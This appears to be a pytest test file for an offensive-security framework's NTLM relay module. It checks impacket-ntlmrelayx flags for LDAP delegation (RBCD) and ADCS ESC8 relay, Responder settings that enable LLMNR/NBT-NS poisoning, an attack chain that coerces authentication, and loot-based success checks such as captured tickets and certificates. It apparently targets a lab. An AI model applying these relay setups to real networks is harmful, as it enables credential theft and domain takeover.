"""Relay capture contracts: real flags, port ownership, typed oracle."""

from __future__ import annotations

import json
import sys
from pathlib import Path

import pytest

REPO_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(REPO_ROOT))

import modules.relay_capture as rc  # noqa: E402


def test_relay_argv_keeps_the_capture_listener_and_real_flags():
    target = Path("/tmp/targets.txt")
    sessions = Path("/tmp/sessions")
    ldap = rc.relay_argv("ldap", "10.0.2.2", target, sessions, "DomainController")
    assert "--no-smb-server" not in ldap
    assert "--no-wsman-server" not in ldap
    assert "--no-ldap-server" not in ldap
    assert "--no-wcf-server" in ldap
    assert "--no-winrm-server" in ldap
    assert "--delegate-access" in ldap
    assert "-ip" in ldap and "10.0.2.2" in ldap

    adcs = rc.relay_argv("adcs", "10.0.2.2", target, sessions, "DomainController")
    assert "--no-smb-server" in adcs
    assert "--http-server" not in adcs
    assert "--adcs" in adcs
    assert "DomainController" in adcs


def test_target_urls_are_protocols_not_bare_ips():
    assert rc.target_url("ldap", "10.0.0.5", "10.0.0.5", "DomainController") == "ldap://10.0.0.5"
    assert rc.target_url("adcs", "10.0.0.5", "10.0.0.9", "DomainController") == (
        "http://10.0.0.9/certsrv/certfnsh.asp"
    )
    assert rc.target_url("winrm", "10.0.0.5", "10.0.0.5", "DomainController") == "http://10.0.0.5@5985/wsman"


def test_responder_config_turns_servers_off_and_poisoners_on():
    original = "[Responder Core]\nSMB = On\nHTTP = On\nLLMNR = Off\nNBTNS = Off\nChallenge = Random\n"
    result = rc.responder_config_text(original)
    assert "SMB = Off" in result
    assert "HTTP = Off" in result
    assert "LLMNR = On" in result
    assert "NBTNS = On" in result
    assert "Challenge = Random" in result


def test_relay_ip_cannot_be_loopback():
    assert rc.validate_ip("10.0.2.2", "relay-ip", allow_loopback=False) == "10.0.2.2"
    with pytest.raises(ValueError):
        rc.validate_ip("127.0.0.1", "relay-ip", allow_loopback=False)


def test_capture_markers_are_mode_typed():
    assert rc.evaluate_capture("ldap", "Delegation rights modified successfully!") is True
    assert rc.evaluate_capture("ldap", "delegation added for host") is False
    assert rc.evaluate_capture("ldap", "SYSTEM") is False
    assert rc.evaluate_capture("adcs", "Certificate saved in /tmp/relay/cert.pfx") is True
    assert rc.evaluate_capture("adcs", "certificate issued") is False
    assert rc.evaluate_capture("adcs", "SYSTEM") is False


def test_loot_artifact_is_the_primary_oracle(tmp_path):
    loot = tmp_path / "loot"
    loot.mkdir()
    (loot / "relay.ccache").write_bytes(b"ccache")
    assert rc.evaluate_capture("ldap", "starting listener\n", loot, 0.0) is True


def test_startup_warning_is_not_capture(tmp_path):
    loot = tmp_path / "loot"
    loot.mkdir()
    warning = "WARNING: delegation is not configured; LDAP session not established\n"
    assert rc.evaluate_capture("ldap", warning, loot, 0.0) is False


def test_start_collect_produces_success_oracle_and_stops_listeners(tmp_path, monkeypatch):
    monkeypatch.setattr(rc, "find_responder_dir", lambda: None)

    class FakeProcess:
        pid = 4242

    spawned: list[list[str]] = []

    def fake_spawn(argv, log, cwd=None):
        spawned.append(argv)
        Path(log).write_text("Delegation rights modified successfully!\n", encoding="utf-8")
        return FakeProcess()

    state = rc.start(
        "ldap",
        "10.0.0.5",
        "10.0.2.2",
        "10.0.0.5",
        "10.0.0.5",
        "DomainController",
        "eth0",
        sessions_dir=tmp_path,
        spawn=fake_spawn,
    )
    directory = tmp_path / "relay" / "ldap_10.0.0.5"
    assert state["target_url"] == "ldap://10.0.0.5"
    assert (directory / "listener.json").exists()
    assert (directory / "targets.txt").read_text(encoding="utf-8") == "ldap://10.0.0.5\n"
    assert spawned and spawned[0][0] == "impacket-ntlmrelayx"

    stopped: list[list[int]] = []
    capture = rc.collect(
        "ldap",
        "10.0.0.5",
        sessions_dir=tmp_path,
        wait_sec=0,
        sleeper=lambda _seconds: None,
        stopper=lambda pids: stopped.append(pids),
    )
    assert capture["status"] == "success" and capture["capture"] is True
    assert (directory / "captured.flag").exists()
    assert stopped == [[4242]]
    assert not (directory / "listener.json").exists()
    assert rc.report("ldap", "10.0.0.5", sessions_dir=tmp_path)["status"] == "success"


def test_winbox_gym_exposes_lab_bridge_address(monkeypatch):
    from modules import winbox_gym

    monkeypatch.setattr(
        "core.config.load_payload",
        lambda: {"winbox_relay_ip": "10.0.2.2"},
        raising=False,
    )
    assert winbox_gym.relay_ip() == "10.0.2.2"

    monkeypatch.setattr("core.config.load_payload", lambda: {"winbox_relay_ip": "bad-ip"}, raising=False)
    assert winbox_gym.relay_ip() == ""


def test_relay_chain_gates_on_listener_artifact():
    from modules.chain_registry import load_all

    chain = load_all()["apt_winbox_relay"]
    steps = {step.id: step for step in chain.steps}
    assert "relay_capture.py start ldap" in steps["relay_start"].run
    assert steps["coerce_auth"].needs_artifacts == ["sessions/relay/ldap_{target}/listener.json"]
    assert steps["relay_rbcd"].needs_artifacts == ["sessions/relay/ldap_{target}/listener.json"]
    assert steps["bind_lhost"].run == "assign lhost {relay_ip}"
    assert steps["bind_lhost"].when == "relay_ip and (not lhost or lhost == '127.0.0.1')"
    assert steps["relay_start"].when and "127.0.0.1" in steps["relay_start"].when


def test_relay_specs_use_artifact_oracle_and_no_invalid_flags():
    from modules.atomic_exploit.parser import load_all

    specs = load_all()
    for spec_id in ("win_ntlm_relay_ldap_rbcd", "win_ntlm_relay_smb", "win_ntlm_relay_winrm", "win_adcs_esc8_relay"):
        spec = specs[spec_id]
        assert spec.success_artifact.startswith("sessions/relay/"), spec_id
        assert spec.shell_indicators == [], spec_id
        command = spec.commands[0].run
        assert "relay_capture.py" in command, spec_id
        assert "--no-wsman-server" not in command and "--no-ldap-server" not in command, spec_id


def test_collect_without_marker_writes_failed_oracle(tmp_path):
    directory = tmp_path / "relay" / "ldap_10.0.0.5"
    rc.write_state(
        directory,
        {"pids": [], "relay_log": str(directory / "ntlmrelayx.log"), "target_url": "ldap://10.0.0.5"},
    )
    capture = rc.collect(
        "ldap",
        "10.0.0.5",
        sessions_dir=tmp_path,
        wait_sec=0,
        sleeper=lambda _seconds: None,
        stopper=lambda _pids: None,
    )
    assert capture["status"] == "no_capture" and capture["capture"] is False
    assert not (directory / "captured.flag").exists()
    assert json.loads((directory / "capture.json").read_text(encoding="utf-8"))["status"] == "no_capture"
